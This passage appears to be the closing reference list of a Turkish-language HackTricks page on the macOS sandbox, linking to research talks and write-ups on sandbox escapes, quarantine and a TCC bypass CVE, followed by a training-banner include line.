- [3] [Jonathan Levin - Apple Sandbox'ı: Girdaba Daha Derinlemesine Bakış (HITB GSEC 2016)](https://www.youtube.com/watch?v=mG715HcDgO8)
- [4] [Mickey Jin - macOS Sandbox'ından Kaçışlarda Yeni Bir Dönem](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/) (XPC hizmetleri üzerinden karantinaya alınmamış dosyaların bırakılması: CVE-2023-27944, CVE-2023-32414, CVE-2023-42977, CVE-2024-27864)
- [5] [The Eclectic Light Company - Açıklayıcı: Karantina](https://eclecticlight.co/2021/12/11/explainer-quarantine/)
- [6] [Vicarius vSociety - CVE-2023-26818 (Sandbox): Telegram kullanarak DyLib Enjeksiyonu ile macOS TCC Atlatması (Bölüm 2)](https://www.vicarius.io/vsociety/posts/cve-2023-26818-sandbox-macos-tcc-bypass-w-telegram-using-dylib-injection-part-2-3?q=CVE-2023-26818)
- [7] [Bir Yürütülebilir Dosya Başlatarak Apple Sandbox'ından Kaçmak](https://wts.dev/posts/sandbox-spawnattrs-escape/)
- [8] [Siguza - Yerleşik profiller için sandbox-exec](https://gist.github.com/Siguza/e9e6e2387b11ee5aec1b1c27c60d43ec)

{{#include ../../../../../banners/hacktricks-training.md}}
